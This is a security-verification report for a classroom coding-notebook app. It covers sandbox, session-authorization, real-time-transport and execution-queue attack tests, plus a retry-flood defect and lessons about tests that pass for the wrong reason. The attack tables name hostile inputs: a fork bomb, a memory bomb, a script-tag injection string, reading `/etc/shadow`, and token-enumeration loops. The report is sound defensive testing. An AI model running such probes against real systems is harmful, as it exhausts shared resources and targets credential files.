And then the client answered each refusal by resyncing again. The refusal was refused for the same reason, and the loop ran at whatever rate the network allowed. **Measured with the guard removed: 5,058 rejections in the first 900 ms, 23,797 within three seconds — roughly eight thousand messages per second from a single browser tab.** Silent: nothing thrown, nothing logged, and the only symptom visible to the user was a notebook that had quietly stopped updating.

This is the significant finding of the phase, and the shape of it is worth generalising:

- **It is remotely triggerable and needs no authorization failure.** Every message is legitimate, sent by a real participant with a valid token, doing nothing they are not entitled to do.
- **It is reachable by accident.** The trigger is bad wifi, not malice. A classroom on a flaky network is the expected environment, so the worst case is thirty tabs doing this at once.
- **The control caused it.** The flood does not exist without the rate limit; the limit is what the client was reacting to. A limit whose refusal provokes more traffic is not a limit.

Three changes, all verified:

1. **A refusal for being too busy is never answered with more traffic.** `RATE_LIMITED` returns from the client's rejection handler without retrying. The client is stale, and the next reconnection or the next detected revision gap will resync it — both events, not retries. Recovery is a single bounded timer, never a loop.
2. **A reconnection costs one resync, not two.** `notebook:resync` and `canonical:resync` merged into one `session:resync` returning both documents, which also guarantees the two are read at the same instant. Requests are coalesced client-side, so two consumers noticing the same missed message cost one request.
3. **The ceiling moved to sixty a minute** — far above any honest client, still bounding the amplification, which is what the number is actually for.

**A throttled client is never silently stale.** Being behind and unable to ask is a state a client can sit in for a while, so it is surfaced: `session:resync` refusals carry `actionId: null` (actions always carry one), which drives a "catching up… this notebook may be out of date" indicator. A notebook that has stopped updating looks exactly like one that is current, and that is the failure the indicator exists to prevent.

Regression-tested at the point that matters: `student-sync.test.ts` exhausts the budget from a real browser and asserts the rejection count stops climbing once the client stops asking. Removing the guard makes it fail with tens of thousands of messages, which is how the numbers above were measured.

**The execution queue produced a second instance, smaller, and it shows the rule needs restating every time a new refusal is added.** Execution acquired two new ways to be refused — `QUEUE_FULL`, and `RATE_LIMITED` against a run rather than a resync. The client's rejection handler early-returns on `RATE_LIMITED` (the fix above) and treated *everything else* as evidence that its document disagreed with the server's, resyncing to settle it. That was correct when written, because every rejection was a document action. `QUEUE_FULL` is not: a run that did not start says nothing about the document. So a refused run was provoking the exact amplification this entry is about — an empty message answered with a whole document.

Measured at **one** extra request rather than eight thousand, because the coalescing added in change 2 above already caught it. That is the defence-in-depth working as intended, and it is also why nobody would have noticed: the symptom was a single redundant fetch, invisible in every existing assertion.

The fix is structural rather than a third reason code. A resync now requires that the refused `actionId` was in `pending`, the set of document mutations this client is awaiting an echo for. A run's `runId` is never in that set, so **every future run-only refusal is handled correctly without anyone remembering to add it** — which is the property the reason-code list did not have.

**The old regression test could not have caught it.** It asserted that the *rejection count* stops climbing, and a resync produces a snapshot rather than a rejection, so the assertion passed while the defect was live. The test now counts every message the tab sends. **Count what leaves the client, not what comes back to it** — the general form is under **A green result for the wrong reason**, where this is one of four instances.

---

## Verification

Mitigations are confirmed by executing the attacks, not by reading the code. The Phase 2 attacks are run through the application UI so the full path is exercised, not just the sandbox in isolation; the Phase 3 session attacks are issued against the running server the way an attacker's own client would issue them; the real-time and execution attacks are driven from a student's own browser console against their own live socket, which is the position a real attacker occupies.

### A green result for the wrong reason

**This has now happened four times, in four different tools, and it is the single most dangerous failure mode in this document.** Naming it once is better than re-deriving the lesson at each site, so the four instances are collected here and referenced from where they occurred.

| # | What reported success | Why it was wrong | What it should have measured |
|---|---|---|---|
| S14 | A student observed no cross-participant events | The attacking edits carried cell ids read from a `data-cell-id` DOM attribute **that does not exist**, so Zod rejected both. Nothing was ever attempted | Whether the attack was *accepted* — the corrected snippets log accept/reject explicitly |
| Q13 | `student-sync.test.ts` asserted the rejection count stopped climbing | The client answered a refusal by fetching something **else** — a whole document. That emits traffic without producing another rejection, so a rejection-only assertion reads green while the defect is live | Every message the tab *sends*: count what leaves the client, not what comes back to it |
| Q3 | A shell health check printed `UP` for Piston | `curl -s … \| head -c 120 && echo UP` — `curl` exits 0 on an empty body, so `&&` fired against a dead container. The first Q3 run reported "30/30 served, peak concurrency 8" with **every job having failed** | Something only a live service can produce — `preflight.ts` checks `runtimes.length`, and would not have made this mistake |
| LAN | The entire suite — unit, browser and bundle — passed | Every id the client mints (cell, action, run — four call sites) came from `crypto.randomUUID()`, which is a **secure-context API**: present on `https://` and on `http://localhost`, absent on any other plain-http origin. On `http://192.168.1.5:5173` the first click of Add cell threw before `dispatch` ran, and so did every edit, run and delete. The suite runs against localhost, the one insecure origin the browser exempts, so it cannot observe this class of defect at all | The app on the origin it will actually be served from. Found by opening it from a second laptop over wifi, not by any test |

The first three share one structure: **an assertion that is satisfied by the absence of evidence rather than by the presence of a negative result.** A refused attack, a wrong-shaped probe, and a dead dependency all produce silence, and silence is what a passing test looks like.

The fourth is a different shape and is worth keeping apart from them. Nothing in it was silent — the code threw loudly — but **it threw only on an origin the tests never run on.** A test against localhost cannot observe a defect that exists only off localhost, no matter how it is asserted, because the environment it runs in is precisely the one where the defect does not exist. The rules below do not help with it; only running the application from the origin it will be served from does. The fix is `src/lib/uuid.ts`, which falls back to a v4 assembled from `crypto.getRandomValues` (not context-gated), and it should be assumed that any other secure-context API — `navigator.clipboard`, `SubtleCrypto`, service workers — carries the same trap until checked.

Two rules come out of it, and they are cheap enough that there is no excuse for skipping either:

1. **Every negative test must first prove the positive.** Before asserting that Alice received nothing, prove Bob's run actually happened — Q4's snippet refuses to report a result unless Bob's marker is in his own stdout, and Q5 reads the student's *code* back over HTTP in the same run precisely so that a broken fixture cannot look like a working denial.
2. **Instrument the channel the defect would travel down**, not the nearest convenient one. Q13's fix is the sharpest example: the rejection count and the outbound message count look equally reasonable until you ask which one a retry loop would actually move.

Three of the four were caught by a human noticing a number that looked too clean, or a button that did nothing. That is not a control, and it is why the corrected snippets in this document log their own preconditions.

### Phase 2 — execution sandbox

| # | Attack | Result |
|---|---|---|
| 1 | `while True: pass` | ✅ Killed at 5,079 ms, classified `timeout`. Service unaffected. |
| 2 | Fork bomb (`while True: os.fork()`) | ✅ `BlockingIOError: [Errno 11]` — `fork()` refused at the 32-process cap. Re-run after the limits fix; the earlier pass was against Piston's default of 64. Sandbox unaffected; see the host-availability caveat under T2. |
| 3 | `print("<script>alert(1)</script>")` | ✅ Rendered as literal text; no script execution. |
| 4 | Outbound connection by hostname | ✅ `socket.gaierror: [Errno -3]` — name resolution unavailable. |
| 5 | Outbound connection by raw IP | ✅ `OSError: [Errno 101] Network is unreachable` — no route exists in the job's network namespace. Not a resolver-only block. |
| 6 | Read `/etc/shadow` | ✅ `PermissionError: [Errno 13]` — jobs run unprivileged. |
| 7 | Enumerate box root | ✅ `['etc','piston','usr','tmp','proc','lib64','lib','dev','bin','box']` — minimal chroot. No `/home`, `/root`, or `/var`. The readable `/etc/passwd` is the jail's own stock file, not the host's. |
| 8 | Write to the language runtime (`/piston/packages/.../socket.py`) | ✅ `PermissionError: [Errno 13]` — runtimes are read-only. A student cannot tamper with the standard library that later submissions import. |
| 9 | Persist a file across runs (`/tmp/escape.txt`) | ✅ Absent on the following run. Each job gets a fresh box; no state carries between students. |
| 10 | Trigger Piston's internal wrapper output (chmod/rename lines) leaking into a student-visible field | ✅ Filtered from `compileOutput`. A program that deliberately prints the identical chmod line to its own stderr at runtime still displays it correctly — confirms the filter targets tool noise, not arbitrary matching text. |
| 11 | Memory bomb (`bytearray(500 MB)`) | ✅ Killed at the 128 MB limit, exit 137, peak reported at 128.0 MB. Classified as `memoryLimit` and shown as a named limit message, not a raw kill. Previously exited 0 having allocated 492.7 MB — this is the test that exposed the missing-limits defect. |
| 12 | Output flood (`print('A' * 2_000_000)`) | ✅ Classified as `outputLimit` at the 1 MB hard cap, with the partial output still shown to the student rather than discarded. |
| 13 | Graceful truncation (`print('A' * 200_000)`) | ✅ Exit 0, no limit tripped, 64 KB delivered with `truncated: true` on the response and rendered as a Notice. Nothing is appended to the stream — stdout comes back matching `/^A+$/` — and a program printing the former `… output truncated` marker is flagged `truncated: false`, so the signal cannot be forged by the party it describes. Exercises the application's own clamp path, which was unreachable while the container cap sat below it. |
| 14 | Sandbox internals leaking into student-visible stderr | ✅ Bash job-control lines, isolate's `Sandbox keeper received fatal signal 6`, and `/piston/packages/...` path prefixes are stripped. A genuine segfault still shows `Segmentation fault`, and a student's own stderr is preserved verbatim. |
| 15 | Open-file exhaustion (open 200 files in `/tmp`) | ✅ `[Errno 24] Too many open files` after 61 student files — 61 plus the three standard descriptors is the 64-file cap. Surfaces as a catchable `OSError`, so the student can handle it rather than being killed. |
| 16 | Compile-stage memory exhaustion (two-dimensional template recursion, ~90,000 instantiations) | ✅ `g++: fatal error: Killed signal terminated program cc1plus`, exit 1, peak 256.0 MB — the ceiling driven exactly to its bound. Died at 5.9 s, inside the 10 s compile timeout, so memory was the binding limit rather than time. Classified as a compile error, not a runtime crash. |
| 17 | Execution service unavailable (Piston container stopped) | ✅ HTTP 503 with body `{"error":"EXECUTION_UNAVAILABLE","message":"Code execution is temporarily unavailable. Please try again."}`. Verified in the network payload, not only the rendered UI. No stack trace, no `ECONNREFUSED`, no `syscall`/`errno`, no internal host or port. |

Test 5 is the one worth distinguishing: a DNS failure alone would be consistent with a blocked resolver and working routes. `ENETUNREACH` on a raw IP shows the namespace has no usable interface, which is a stronger property than a firewall rule.

Test 8 was the most consequential. A writable runtime directory would allow one student to modify code that every subsequent submission imports — affecting other users, not just themselves.

### Phase 3 — sessions, identity and ownership

Run by hand against a live server: one teacher (the owner) and two students, Alice and Bob. Every attack is issued the way the attacker's own client would issue it, carrying Alice's real token — nothing here is a unit test standing in for a request. Where a refusal could plausibly have been returned by a handler that nevertheless wrote, the victim's state is read back afterwards, because a status code is not by itself evidence that nothing changed.

| # | Attack | Result |
|---|---|---|
| A1 | Student reads the roster — `GET /sessions/:id/participants` | ✅ 403 `FORBIDDEN`, "Only the session owner can do this." |
| A2 | Alice reads Bob's workspace — `GET …/participants/<bob>/workspace` | ✅ 403. The one route that takes a participant id, refused for a non-owner. |
| A3 | Alice reads **her own** workspace through the teacher's participant route | ✅ 403. Owner-only for every id, including the caller's own — Alice has a route that needs no id at all. |
| A4 | Student sends `session/setLanguage` | ✅ 403. The language is a property of the session, so changing it is the owner's. |
| A5 | Action body with `role: 'teacher'` added | ✅ 400 `INVALID_REQUEST`. `.strict()` rejects the field rather than dropping it. |
| A6 | Action body with `participantId` added | ✅ 400 `INVALID_REQUEST`. |
| A7 | `cell/edit` naming a cell id shared with the teacher and with Bob | ✅ 200 — and it landed only in Alice's fork. Teacher and Bob still show `4e841342-…` carrying `print("hello, opcode")`, confirmed in the console **and** on screen. |
| A8 | Student sends `DELETE /sessions/:id` | ✅ 403. |
| A9 | Cross-session read — Alice's valid token, a different session's id in the URL | ✅ 404, "This session does not exist, or you are not part of it." The same body an unknown token receives. |
| A10 | `language` supplied in the execute body | ✅ 400. The session decides what runs. |
| A11 | Inspect the issued token | ✅ 43 base64url characters (32 bytes) and nothing readable in it — no role, no session id, no participant id. |
| A12 | Read the student's own session view | ✅ `role` present, `joinCode` absent. |
| A13 | Enumeration — well-formed wrong codes submitted in a loop | ✅ Ten identical `JOIN_FAILED` 404s, then 429, "Too many failed attempts." A **correct** code submitted while rate-limited: still 429. |
| A14 | Owner ends the session, then a student uses their token | ✅ Alice's token 404s immediately. |

**A7 is the row that matters**, and it is the only attack here that succeeds by design. The request is legitimate, the id is real, the response is 200 — and the control is not whether the write happened but *where it landed*. That is why the shared-cell-id decision is written down as a precondition rather than left as an implementation detail: if forks ever start regenerating ids, this attack stops being meaningful while continuing to pass.

**A3 and A9 are the two easiest to get subtly wrong.** A3 tempts an "of course you may read your own" branch, which exists only to make the dangerous path reachable by more callers. A9's intuitive answer is 401 or 403, and both would confirm that the session id in the URL is real — turning every legitimate token into a session-enumeration tool.

**A13's last clause is worth reading twice.** `skipSuccessfulRequests` skips *counting* a success; it does not refund what came before, so a lucky hit cannot buy back a burned budget. The cost of that direction is real and is recorded under **Known limitations**.

#### Two notes from running it

- **`.strict()` earned its keep on the attacker's own typo.** The `cell/edit` field is `id`, not `cellId`; the first attempt used the wrong name and the response said `Unrecognized key: "cellId"` immediately. That is precisely the behaviour the schema comment claims for a smuggled field — fail loudly at the edge rather than succeed with the extra field quietly dropped — demonstrated on a benign mistake rather than a malicious one.
- **A missing field is not named.** `z.flattenError` is applied at the top level, so an issue *inside* `action` collapses onto that one key and arrives as `Invalid input: expected string, received undefined` with no path. Unrecognised keys survive the flattening (which is why the point above worked); missing ones do not. Recorded as a limitation rather than fixed.

### Phase 3 — the real-time transport

Run by hand against a live server with three browsers: the teacher, and two students, Alice and Bob. Every connection attempt is actually made — nothing here reads the middleware and reasons about what it would do — and the payload audits are performed on captured traffic in a student's own console.

`window.__opcodeRealtime` is a development-only handle that exposes the live socket and opens fresh ones. It grants nothing: it takes a token the holder already has, and `session-token.ts` already accepts in writing that any script on the page can read that token. It exists so these attacks can be *executed* rather than described. It is compiled out of production builds — see the NODE_ENV note under **Known limitations**.

| # | Attack | Result |
|---|---|---|
| S1 | Connect with no auth payload | ✅ `SESSION_NOT_FOUND` |
| S2 | Connect with a garbage token | ✅ identical |
| S3 | Connect with a valid token but another session's id | ✅ identical |
| S3b | Handshake carrying `role: 'teacher'` | ✅ identical — `.strict()` refuses the extra key rather than dropping it |
| S4 | Connect with a token whose session has ended | ✅ identical. **S1–S4 are byte-identical**, so a handshake cannot be used to learn whether a session exists. |
| S5 | Student emits `session/setLanguage` over their socket | ✅ `FORBIDDEN`; the language everyone else sees is unchanged |
| S6 | Student emits `roster:resync` | ✅ `FORBIDDEN`, and no roster is delivered — the refusal is not the point, not enumerating the class is |
| S7 | Student emits an action carrying `participantId` | ✅ `INVALID_MESSAGE` — refused, not ignored |
| S8 | Student emits `cell/edit` on a cell id shared with the teacher | ✅ applied to their own fork only; teacher's canonical document unchanged on reload |
| S9 | Duplicate tab, type in one | ✅ the other follows; neither applies its own edit twice |
| S10 | Go offline, type, restore | ✅ banner shown; the typed text is offered back rather than lost (see below) |
| S11 | Loop `session:resync` | ✅ refused past the budget, and the client does not retry into a flood (T9) |
| S12 | Inspect WS and polling request URLs | ✅ the token appears in no URL — it travels in the CONNECT packet body |
| S13 | Teacher ends the session | ✅ every student tab drops to the gate with no refresh |
| **S14** | **Fan-out scoping** — Bob edits his fork with Alice recording every event via `onAny` | ✅ **Alice receives nothing.** Zero events, DOM unchanged. Then the teacher edits: Alice's `canonical:changed` payload carries exactly `rev` and `action`, with no `participantId`, `displayName`, `tokenHash`, `workspaces`, `joinCode` or `online`, and no trace of Bob's text. |
| **S15** | **Churn** — 20 reconnections, then 20 independent connections opened and closed | ✅ client listener count 17 → 17; teacher's roster shows 3 entries, 3 unique, no duplicates and nobody stuck online. |

**S14 is the first push-model attack in this document, and it is the one the earlier phases could not have run.** Every earlier attack in this document was pull-model: ask for something, be checked, be answered. A push transport inverts that — the server decides who receives what, and a student who receives something they should not need never have asked for it. So the test records *every* event with `onAny` rather than checking known event names, because "no event of any kind" is only verifiable if you also record the ones you did not think to look for.

**S14 also found a real defect, and the way it was found is the point.** One teacher edit arrived at Alice as **two** `canonical:changed` events, rev 3 and rev 4, carrying byte-identical text including an identical `Date.now()` timestamp — which is what ruled out two manual runs and identified it as one action producing two writes. Monaco's `onDidChangeModelContent` does not distinguish a keystroke from a programmatic `setValue`, so applying a remote change was being reported back up as a local edit and written straight to the server. It self-limited after one round trip, so it never looked like a loop; it looked like every remote change costing an extra revision.

That is a **correctness** bug rather than a security one, and it is rated as such. Its real consequence is two tabs: the receiving tab wrote the change back *as its own*, so a person typing in one tab could lose an update to the other tab's echo of older text. Fixed with a guard around the programmatic write, regression-tested in a real browser, and the test verified to fail without it.

**An earlier S14 run was a false pass**, and is the first of the three collected under **A green result for the wrong reason** above. The snippet read cell ids from a `data-cell-id` DOM attribute that does not exist, so both edits were rejected by Zod and Alice correctly observed nothing — an empty result indistinguishable from a clean pass. The corrected snippets read ids off the socket and log accept/reject explicitly.

**S15's third step failed silently, and that is how T9 was found.** Twenty reconnections spent two resyncs each against a twelve-per-minute budget; everything past the twelfth was refused, and the client answered each refusal with another resync. The full analysis is under T9.

**On S10 — offline edits are no longer lost.** The real-time design accepts that a client cannot write while disconnected and that the server's snapshot is authoritative on reconnect. What was unacceptable was the *discard path*: the text was dropped from the reducer, and Monaco's `setValue` destroys the undo stack along with the content (`textModel.js`, `_commandManager.clear()` under the comment "Destroy my edit history and settings"), so not even Ctrl+Z could reach it. A student on bad wifi lost work with a banner as the only warning. Text this client can prove it failed to send is now kept in a bounded per-cell slot and offered back; the whole path is exercised with real keystrokes in a browser.

### Phase 3 — the execution queue

Run by hand from a student's own DevTools console against their own live socket, the same position as the S-series. Four of the fourteen planned attacks were run; the rest are listed as outstanding at the end of this section rather than quietly dropped.

The queue is the first subsystem in this project to carry data that is genuinely *private*. A student's code is not: the teacher can read any fork, by an owner-gated route that existed before the queue did. A student's **program output** is read by nobody but them, which makes fan-out scoping a stronger claim here than it was for documents, and Q4 is the attack that has to hold it up.

| # | Attack | Result |
|---|---|---|
| Q4 | Bob runs a program printing a unique marker while Alice records **every** event with `onAny` | ✅ **Alice receives nothing at all** — `totalEvents: 0`, no event names of any kind, marker absent from every payload |
| Q8 | Alice fires 60 `run:cancel` at a cell id she shares with Bob, spread across the entire life of his run | ✅ Bob's run reaches `done` with output intact; no `CANCELLED`; Alice receives no rejection either |
| Q11 | Two runaway programs, measuring total forwarded output | ✅ **65,536 bytes total** in both cases; a 20-byte stderr survived intact beside a 65,516-byte stdout |
| Q13 | 60 `run:submit` past both the execute budget and the queue depth cap, measuring outbound traffic for 45 s afterwards | ✅ T9 property holds — outbound flat, zero retries. **Found a real defect** (below) |
| Q3 | 30 and then 59 students submitting simultaneously, measuring peak concurrency, wait distribution and host memory | ✅ Cap held at exactly 8 in every run, no starvation, queue drained clean. **At 59 students compiling, 11 jobs were dropped** (below) |
| Q5 | Teacher records every event with `onAny` while a student runs a marker program, then reads that student's code over the owner-gated route | ✅ Teacher receives **0 events**; marker absent. The same teacher reads the student's **code** with HTTP 200 — the asymmetry is deliberate and demonstrated in one run |

**Q11 is the only direct measurement of a constant this phase changed, and it is the reason the change was made.** `MAX_STREAM_BYTES` was applied to stdout, stderr and compile output *independently*, so the real per-job ceiling was three times the number the name implied — up to 196,608 bytes. That never mattered while a result was one HTTP response body read by one client. It matters once a result is a broadcast to every connection its owner holds, and a class finishing together turns 192 KB per job into megabytes of socket writes. Renamed to `MAX_RESULT_BYTES` and applied to the sum, because a constant whose name says "stream" while it bounds a whole result is the overstatement this document already records under **Known limitations**.

The second row of Q11 is the part worth keeping. A flat third each would be the obvious split and is worse in the case that actually happens: a program printing a megabyte to stdout while writing forty bytes of stderr would have its stderr kept and its stdout cut at ~21 KB, throwing away 43 KB of budget the other streams had no use for. The budget is instead offered smallest-first, so small streams take what they need and hand the rest on. Measured: `SHORT-ERROR-KEEP-ME\n` is 20 bytes and got **all 20**, with stdout taking the remaining 65,516. **The short error message a student actually needs to read is the one that always survives.**

**Q13 found the significant defect of this phase, and it is a direct descendant of T9.** The flood measurement was clean — outbound traffic from the tab sat flat at 62 messages across t+1 s, t+4 s, t+10 s and t+45 s, with 56 refusals, 4 accepted and every one of the 60 submissions accounted for. But the count moved by exactly **one** between the burst ending and the first sample, and that one message was a full document resync.

`useNotebook`'s rejection handler early-returns on `RATE_LIMITED` — T9's own fix — and treats everything else as "the server refused something I already applied locally, so we now disagree, and resyncing is the only honest response". That was true when it was written, because every rejection *was* a document action. Phase 3 added refusals that are not: `QUEUE_FULL` means a run did not start, and says nothing whatever about the document. So an execution refusal was provoking exactly the amplification T9 exists to bound — an empty message answered with a whole document.

It was bounded to one request rather than sixteen, because resync coalescing already caught it, so this is not a second T9. **But it is T9's shape**, and the fix is structural rather than another reason code: the resync now requires that the refused `actionId` was in `pending`, the set of document mutations awaiting an echo. A run's `runId` is never in that set, so every future run-only refusal is handled correctly without anyone having to remember to add it.

**The regression test had to change to catch it** — the second of the three collected under **A green result for the wrong reason** above. `student-sync.test.ts` asserted that the *rejection count* stops climbing, and that assertion passes here, because the resync produced a snapshot rather than a rejection. The test now patches `socket.emit` and counts every message the tab sends. Removing the guard makes it fail with `expected 1 to be +0`, reproducing the hand-run number exactly.

**Q8's first run was invalid, and it is recorded for the same reason S14's false pass is.** The snippet had Bob sleep six seconds against a five-second `runTimeoutMs`, so his program was killed before reaching its `print` and the marker check failed while the system was behaving perfectly. The visible symptom — `markerIntact: false` — looked like a leak and was a mistake in the attack. The corrected run also fixed a second weakness: rather than Alice landing one cancel at a lucky moment inside a two-second window, she pre-arms a loop firing every 200 ms for twelve seconds, so she is hammering cancel across the *entire* lifetime of Bob's job. That is strictly the stronger attack, and it is the one recorded above.

**Q4 nearly produced a false pass of its own, and the guard held.** The verification snippet carries a placeholder marker and throws if it has not been replaced, so a run that would have reported `markerFound: false` against the literal string `PASTE-BOBS-MARKER-HERE` refused to report anything at all. The recorded result is from a clean run: recorder cleared, Bob's run completed with a real marker, then verified.

**Q3 is the first aggregate measurement in this project, and it changed what T2 says.** Every prior figure in this document bounded one job; the ceiling under T2 had been arithmetic since Phase 2. Three runs, each booting the real app and driving one real socket per student against real Piston:

| run | served | peak concurrent | median wait | max wait | wall |
|---|---|---|---|---|---|
| 30 students, Python | 30/30 | **8** (cap 8) | 1.4 s | 3.8 s | 4.9 s |
| 30 students, C++ | 30/30 | **8** (cap 8) | 6.0 s | 17.1 s | 20.7 s |
| 59 students, C++ | **48/59** | **8** (cap 8) | 16.3 s | 29.0 s | 33.3 s |

**The cap holds exactly.** Peak concurrency was 8 in every run and never once exceeded it, sampled from the queue itself rather than inferred from message timing. Nobody was starved — every student reached `running` or was told why not — and the queue drained to `running=0 waiting=0 lanes=0` each time, so there is no leak on the path that matters most.

**The memory arithmetic was pessimistic by more than an order of magnitude, and that is worth correcting rather than quietly enjoying.** T2 reasons from 256 MB per compiling job, so a cap of 8 predicts ~2 GB. Measured peak for the Piston container during 30 concurrent C++ compiles was **92 MiB against a 3.83 GiB VM — 2.4%**. The reason is that 256 MB is the *limit isolate enforces*, not what a compile consumes: it is the ceiling a pathological job would hit, not a prediction for a normal one. T2's figure remains the right number for sizing, because sizing must survive the pathological case; it is simply not the number to expect on a dashboard.

**What actually binds is time, not memory — and at full seat capacity it fails.** At 59 students all compiling at once, **11 jobs were dropped with `QUEUE_TIMEOUT`** before ever reaching a runtime. Not refused at submit, not starved by unfairness: admitted, queued, and then aged out against the 30-second ceiling while eight-at-a-time drained ahead of them.

The capacity is `MAX_CONCURRENT_JOBS × MAX_QUEUE_WAIT_MS ÷ job duration` — `8 × 30 s ÷ 5 s = 48` students. **Exactly 48 were served.** Both constants are individually well-argued and live in different arguments, one about memory and one about attention span; nobody multiplied them, and their product is a class size smaller than the sixty seats the product sells. Five options and the trade on each are under **Known limitations**.

That is precisely the T2 pattern this document already names — *a correctly-enforced limit on the inner unit says nothing about the sum* — arrived at from a third direction. The queue was built to answer it for memory and it answers memory well. It introduced a new aggregate of its own, in the units nobody was watching.

**Q5 proves a decision rather than an absence, which is why it is worth running separately from Q4.** A teacher who receives nothing because the fixture was broken looks identical to a teacher correctly denied. So the run does both halves from one identity: the teacher records every event with `onAny` while the student runs a marker program — **0 events, marker absent** — and then reads that same student's *code* over the owner-gated Phase 3a route and gets **HTTP 200 with the marker in it**. Code readable, output not, in a single run. The asymmetry is the product decision, and it is now observed rather than reasoned about.

**Not run.** Q1, Q2, Q6, Q7, Q9, Q10, Q12 and Q14. Q1 and Q2 (fairness by hand) are the notable remainder; the property is covered deterministically in `queue-fairness.test.ts`, and Q3 showed no starvation across 59 competing participants, but neither is the adversarial single-flooder case run against a live server.

**Reproducing Q3 and Q5.** Both are scripted, because thirty simultaneous participants is not a thing a person drives from a console: `server/test/manual/q3-concurrency.ts` (`STUDENTS`, `LANGUAGE` env vars) and `server/test/manual/q5-teacher-output.ts`, run with `npx tsx`. They are deliberately outside `vitest.config.ts`'s `test/**/*.test.ts` glob — they take tens of seconds against real Piston, which is a measurement, not a gate on every commit. **They must be re-run on any hardware change**, because every number above is a property of this machine.

**One observation the attacks surfaced without being aimed at it.** `run:cancel` consumes no rate-limit budget — Alice's 60 cancels were all accepted. Each is a lane lookup that finds nothing, so it is cheap and it is not recorded as a finding, but it is an unmetered verb on an authenticated socket and is named here rather than left unmentioned.

### Automated coverage

The attack run above is the evidence; the suite is what keeps it true after the next change. `npm test` in `server/` — **18 files, 231 passing, 1 skipped**, the skip being the `REQUIRE_PISTON=1` guard that only runs when that variable is set and exists so a misconfigured pipeline cannot skip its way to green. `npm test` at the root — **6 files, 95 passing, 4 skipped**, the skips being browser and API preflight guards.

Every negative test attempts an actual violation and asserts both the refusal and that nothing moved:

- **`session-authz.test.ts`** — the authorization suite, and the mirror of the table above. Each document action is attempted by a student against a cell id shared with the teacher and with the other student, then *both* victims' documents are read back. It opens with a test asserting that forks share cell ids: not a security property but the precondition for everything after it, failing loudly if that ever changes, because the rest of the file would keep passing while no longer testing anything.
- **`session-join.test.ts`** — that an unknown code and an ended session are byte-identical, that the failure body names no reason at all, that a malformed code is a distinct 400, that lowercase and hyphenated codes are rejected rather than normalised, that the alphabet excludes every ambiguous glyph, and that draws are neither repeating nor biased toward the front of the alphabet.
- **`session-ratelimit.test.ts`** — the tiers, and that a success does not clear an attacker's accumulated failures.
- **`join-code-strength.test.ts`** — the arithmetic tripwire. Needs nothing running.
- **`session-expiry.test.ts`** — that expiry is enforced on read with the sweeper never running, that activity postpones it but cannot postpone the absolute cap, and that a reaped session takes its join code and every issued token with it.
- **`session-store.test.ts`** — the store contract, including the copy-on-both-sides behaviour that keeps a Redis swap from silently losing writes.

The real-time transport adds six server suites and four on the client:

- **`socket-handshake.test.ts`** — every refusal actually attempted against a live socket: no token, bad token, a valid token for another session, an ended session, a payload carrying `role` or `participantId`, an array-shaped session id. Refusals are collected as a set and compared, so the suite fails if any future case is given its own message — which is how an oracle gets reintroduced: not by someone deciding to leak, but by someone adding a helpful error.
- **`socket-authz.test.ts`** — T3 over the transport it was originally written about. Each attempt is followed by reading *both* victims — the canonical document and the other student's fork — back over HTTP, because a refusal that left the document changed anyway would pass a test that only checked the refusal.
- **`socket-broadcast.test.ts`** — the load-bearing test is the first one, and it is not about sockets: a teacher who edits over **HTTP** must still push to the class. That is what proves the broadcast comes from the event bus inside `applyAction` rather than from the socket handler — the difference between "both write paths announce" and "the new one does, and the old one went quiet", which no amount of socket-to-socket testing would reveal.
- **`socket-two-tabs.test.ts`** — one participant, several connections: both accepted, both in the participant room, the same `actionId` delivered to each, and presence counting participants rather than connections so a second tab does not make the roster flicker.
- **`socket-reconnect.test.ts`** — that a reconnection is answered with a snapshot and never a replayed backlog, that a fork's revision is its own sequence, and that a student's divergence survives a reconnect while the teacher moves on.
- **`socket-limits.test.ts`** — the anti-drift test: both transports driven to their refusal point, with the counts compared. It fails if either side is given its own hardcoded number.
- **`realtime-listeners.test.ts`** *(client)* — the leak counter, including the case it exists for: the same handler subscribed twice needs two removals. A registry that deduplicated by function identity would report a healthy zero while a live handler was still attached.
- **`notebook-lifecycle.test.ts`** *(client, extended)* — listener count invariant across a cell mount/unmount cycle, and **zero** after the session ends and the tree unmounts, read through a reference captured before teardown.
- **`student-sync.test.ts`** *(client)* — the student half in a real browser: the canonical pane renders and updates live, the student's own copy is untouched by a teacher edit, the pane contains no Monaco instance, a sibling tab's edit is applied once rather than echoed back, offline text is offered back after resync, and exhausting the resync budget does not start a flood.
- **`no-dev-globals.test.ts`** *(client)* — builds the real bundle and greps it for the dev-only handle. It runs the build with `NODE_ENV=test` **on purpose**: that is the value that used to ship the handle, so passing under it is what proves the guard no longer depends on the environment.

The execution queue adds four server suites:

- **`queue-fairness.test.ts`** — dispatch order, driven against the queue itself with an injected runner and an injected clock. "One student's fifty jobs do not starve the class" is a statement about scheduling, and scheduling is not something you can assert reliably by racing real requests at a real Piston; the socket-level properties live in `job-routing.test.ts` instead. It caught a real defect in the first implementation: textbook round-robin moved a served lane to the back of an array, which is a no-op when that lane is the only one, so every lane created afterwards queued up *behind* a participant who had already had a turn. Replaced with least-recently-served, where a lane that has never run carries a lower tick than any lane that has, so a newcomer always precedes a repeat by construction.
- **`job-routing.test.ts`** — Q4's and Q8's properties, in the suite. Records with `onAny` for the same reason S14 does, and checks the *serialised* payload for a unique marker rather than checking event names, so output leaking on an unexpected event would still be caught. Also pins the absences: a submit carrying `participantId`, `language` or `jobId` is refused rather than stripped, and four invented job-reading verbs produce no reply of any kind.
- **`queue-limits.test.ts`** — the depth cap, the wait ceiling, and the two transports driven to their execute refusal points. One test is named for a limitation rather than a guarantee — see the execute-budget entry under **Known limitations**.
- **`expiry-reclamation.test.ts`** — the expiry-reclamation contract change described under **Known limitations**: that expiry now publishes `session/ended`, drops sockets, clears presence, and cannot resurrect a session or release a join code that has since been re-claimed. Uses an injected instant rather than fake timers, which would otherwise interfere with Socket.IO's heartbeat.

### Not yet verified

| Attack | Status |
|---|---|
| Prompt-injection suite | Not applicable until Phase 5. |
| Socket-level authorization | ✅ **Verified in Phase 3** (S1–S15). The handshake resolves a connection to a participant once and every authorization decision is keyed on that participant; the socket layer contains no authorization check that does not already exist in Phase 3. |
| Session expiry against live sockets | ✅ **Fixed and covered in Phase 3** by `expiry-reclamation.test.ts`, using an injected instant. Still **not verified by hand** at a real four-hour TTL — the suite moves the sweeper's decision point rather than the clock, so a genuinely idle four-hour classroom with a live socket remains untested. |
| Execution output confined to its owner | ✅ **Verified in Phase 3** against a fellow student (Q4, Q8) and against the teacher (Q5). Q5 confirms the converse in the same run — the teacher *can* read that student's code, HTTP 200 — so the asymmetry is an observed decision rather than an untested claim. |
